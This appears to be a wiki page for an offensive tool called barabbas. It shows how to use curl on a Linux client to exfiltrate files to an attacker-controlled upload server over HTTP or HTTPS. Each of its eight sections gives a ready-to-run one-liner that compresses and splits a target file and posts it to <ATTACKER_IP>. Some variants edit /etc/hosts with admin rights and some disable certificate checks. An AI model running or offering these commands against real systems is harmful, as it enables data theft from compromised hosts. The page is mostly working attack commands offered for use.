# ```curl```

## Client overview

* ```curl```
  * encountered not that often, across various distributions, by default
    * popular/widely-used tool - often additionally installed
  * for X.509 certificate validation to work, its Common Name field must contain one of the following:
    * a locally DNS-resolvable hostname/FQDN
      * solved, by modifying the ```hosts``` file (requires local administrative privileges)
    * the IP address of the listening network interface (that is being accessed)
      * does not require local administrative privileges
  * works good/reliable
  * decent speed (slower, compared to ```wget```)

## HTTPS; authentication - check certificate - CN contains hostname

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_hostname_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_hostname_2.jpg">
</p>

## HTTPS; authentication - check certificate - CN contains IP address

1. [SERVER] - setup web server
```
sudo su
barabbas -cn "<ATTACKER_IP>"
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_ip_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_ip_2.jpg">
</p>

## HTTPS; authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl -k -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTPS; no authentication - check certificate - CN contains hostname

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTPS; no authentication - check certificate - CN contains IP address

1. [SERVER] - setup web server
```
sudo su
barabbas -da -cn "<ATTACKER_IP>"
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTPS; no authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl -k -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTP; authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## HTTP; no authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```